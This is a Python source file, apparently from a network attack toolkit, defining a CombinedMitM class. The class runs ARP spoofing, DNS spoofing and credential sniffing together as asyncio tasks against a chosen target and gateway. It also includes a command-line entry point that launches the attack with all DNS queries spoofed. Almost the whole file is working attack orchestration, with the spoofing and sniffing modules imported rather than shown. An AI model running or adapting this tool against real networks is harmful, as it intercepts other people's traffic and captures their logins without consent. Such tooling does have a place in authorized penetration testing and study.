"""Combined MitM — ARP + DNS + credential capture orchestrated as asyncio tasks."""

from __future__ import annotations

import asyncio
from typing import TYPE_CHECKING, Optional

from rich.console import Console
from rich.panel import Panel

if TYPE_CHECKING:
    from core.session import Session

console = Console()


def _flatten_exceptions(exc: BaseException) -> list[BaseException]:
    """Recursively flatten a (Base)ExceptionGroup into a flat list of leaf errors.

    Falls back to ``[exc]`` for ordinary exceptions, so callers can treat
    TaskGroup output (3.11+) and plain exceptions uniformly.
    """
    inner = getattr(exc, "exceptions", None)
    if not inner:
        return [exc]
    flat: list[BaseException] = []
    for sub in inner:
        flat.extend(_flatten_exceptions(sub))
    return flat


class CombinedMitM:
    """
    Orchestrates ARPSpoofer + DNSSpoofer + CredentialSniffer as concurrent
    asyncio tasks (not threads).

    All components share the same session state. The TaskGroup ensures that
    if any component raises an unhandled exception, all others are cancelled
    and cleanup runs in every module's finally block.

    Requires Python ≥ 3.11 for asyncio.TaskGroup.
    Falls back to asyncio.gather on 3.10.
    """

    def __init__(self, session: "Session") -> None:
        self.session = session
        self._stop_event = asyncio.Event()
        self._watch_task: Optional[asyncio.Task] = None

    async def run(self) -> None:
        """
        Full MitM attack chain.

        Phase 1: Setup — resolve MACs, enable IP forwarding, configure rules
        Phase 2: Attack — concurrent ARP + DNS + creds + optional dashboard
        Phase 3: Cleanup — restore ARP, disable IP forwarding, generate report
        """
        s = self.session

        # ── Phase 1 ──────────────────────────────────────────────────────
        console.print(Panel.fit(
            "[bold cyan]Combined MitM — Phase 1/4: Setup[/bold cyan]",
            border_style="cyan",
        ))

        if not await self._resolve_macs():
            console.print("  [red]MAC resolution failed. Aborting.[/red]")
            return

        console.print("  [green]✓[/green] MACs resolved")
        s.log_event(f"MitM started: {s.target_ip} ↔ {s.gateway_ip}")

        if "combined_mitm" not in s.attacks_run:
            s.attacks_run.append("combined_mitm")

        # ── Phase 2 ──────────────────────────────────────────────────────
        console.print(Panel.fit(
            "[bold cyan]Combined MitM — Phase 2/4: Starting attack coroutines[/bold cyan]",
            border_style="cyan",
        ))
        console.print("  [dim]Press Ctrl+C to stop and restore\n[/dim]")

        from attacks.arp_spoof import ARPSpoofer
        from attacks.dns_spoof import DNSSpoofer
        from capture.credential_sniffer import CredentialSniffer

        arp   = ARPSpoofer(s)
        dns   = DNSSpoofer(s)
        creds = CredentialSniffer(s)

        self._register_stop_hooks(arp, dns, creds)

        try:
            await self._run_all_tasks(arp, dns, creds)
        except KeyboardInterrupt:
            console.print("\n  [yellow]Ctrl+C — stopping attack...[/yellow]")
        except Exception as exc:
            # asyncio.TaskGroup (3.11+) raises an ExceptionGroup aggregating
            # child-task failures; asyncio.gather (3.10) returns them instead.
            # Flatten either shape so we never leak an except* (3.11-only syntax).
            for err in _flatten_exceptions(exc):
                console.print(f"  [red]Task error: {err}[/red]")
        finally:
            await self._cleanup(arp, dns, creds)

    # ── Internal Helpers ───────────────────────────────────────────────────

    async def _resolve_macs(self) -> bool:
        """Resolve target and gateway MACs via ARP. Returns False on failure."""
        from attacks.arp_spoof import get_attacker_ip, get_attacker_mac, resolve_mac
        s = self.session
        loop = asyncio.get_running_loop()

        console.print(f"  [*] Resolving MAC for {s.target_ip}...")
        s.target_mac = await loop.run_in_executor(
            None, resolve_mac, s.target_ip, s.iface
        ) or ""

        console.print(f"  [*] Resolving MAC for {s.gateway_ip}...")
        s.gateway_mac = await loop.run_in_executor(
            None, resolve_mac, s.gateway_ip, s.iface
        ) or ""

        s.attacker_mac = get_attacker_mac(s.iface)
        s.attacker_ip  = get_attacker_ip(s.iface)

        if not s.target_mac:
            console.print(f"  [red]Could not resolve MAC for {s.target_ip}[/red]")
            return False
        if not s.gateway_mac:
            console.print(f"  [red]Could not resolve MAC for {s.gateway_ip}[/red]")
            return False

        console.print(f"  Target:   {s.target_ip} → [cyan]{s.target_mac}[/cyan]")
        console.print(f"  Gateway:  {s.gateway_ip} → [cyan]{s.gateway_mac}[/cyan]")
        console.print(f"  Attacker: {s.attacker_ip} ({s.attacker_mac})")
        return True

    def _register_stop_hooks(self, arp, dns, creds) -> None:
        """Register the stop event to cascade to all modules."""
        async def _watch():
            await self._stop_event.wait()
            await arp.stop()
            await dns.stop()
            await creds.stop()

        self._watch_task = asyncio.ensure_future(_watch())

    async def _run_all_tasks(self, arp, dns, creds) -> None:
        """Run all attack tasks. Uses TaskGroup on 3.11+, gather on 3.10."""
        import sys
        if sys.version_info >= (3, 11):
            async with asyncio.TaskGroup() as tg:
                tg.create_task(arp.start(),   name="arp_spoof")
                tg.create_task(dns.start(),   name="dns_spoof")
                tg.create_task(creds.start(), name="cred_sniffer")
                tg.create_task(self._duration_watchdog(), name="watchdog")
        else:
            await asyncio.gather(
                arp.start(),
                dns.start(),
                creds.start(),
                self._duration_watchdog(),
                return_exceptions=True,
            )

    async def _duration_watchdog(self) -> None:
        """Auto-stop the attack after session.duration seconds if set."""
        s = self.session
        if s.duration is None:
            # Wait indefinitely until stop_event
            await self._stop_event.wait()
            return

        console.print(f"  [dim]Auto-stop in {s.duration}s[/dim]")
        await asyncio.sleep(s.duration)
        console.print(f"\n  [yellow]Duration {s.duration}s reached — stopping[/yellow]")
        self._stop_event.set()

    async def _cleanup(self, arp, dns, creds) -> None:
        """Phase 3: Cleanup — signal stop to all tasks."""
        console.print(Panel.fit(
            "[bold cyan]Combined MitM — Phase 3/4: Cleanup[/bold cyan]",
            border_style="cyan",
        ))
        self._stop_event.set()
        await asyncio.sleep(0.5)  # allow tasks to see the stop event

        # Cancel the stop-watcher so it does not outlive the attack.
        if self._watch_task is not None and not self._watch_task.done():
            self._watch_task.cancel()
            try:
                await self._watch_task
            except (asyncio.CancelledError, Exception):
                pass

        # Report summary
        s = self.session
        console.print("\n  [bold]Session Summary[/bold]")
        console.print(f"  Duration:   {s.duration_seconds:.0f}s")
        console.print(f"  ARP sent:   {s.stats.arp_sent}")
        console.print(f"  DNS forged: {s.stats.dns_forged}")
        console.print(f"  Creds:      {len(s.captured_creds)}")
        console.print()
        s.log_event("MitM stopped")

        # Generate report
        await self._generate_report()

    async def _generate_report(self) -> None:
        """Generate JSON/Markdown/HTML report on session end."""
        console.print("  [*] Generating session report...")
        from core.logger import HMACChainedLogger
        from core.reporter import Reporter

        logger = HMACChainedLogger(self.session.session_id)
        reporter = Reporter(self.session, logger)
        loop = asyncio.get_running_loop()
        json_p, md_p, html_p = await loop.run_in_executor(None, reporter.generate_all)
        console.print("  [green]✓ Reports saved:[/green]")
        console.print(f"      JSON:     {json_p}")
        console.print(f"      Markdown: {md_p}")
        console.print(f"      HTML:     {html_p}")


if __name__ == "__main__":
    import sys

    from core.session import new_session

    s = new_session()
    s.iface      = sys.argv[1] if len(sys.argv) > 1 else "eth0"
    s.target_ip  = sys.argv[2] if len(sys.argv) > 2 else ""
    s.gateway_ip = sys.argv[3] if len(sys.argv) > 3 else ""
    s.fake_ip    = sys.argv[4] if len(sys.argv) > 4 else "10.0.0.100"
    s.arp_mode   = "mitm"
    s.dns_mode   = "spoof_all"
    s.spoof_all  = True

    mitm = CombinedMitM(s)
    try:
        asyncio.run(mitm.run())
    except KeyboardInterrupt:
        print("\nStopped.")
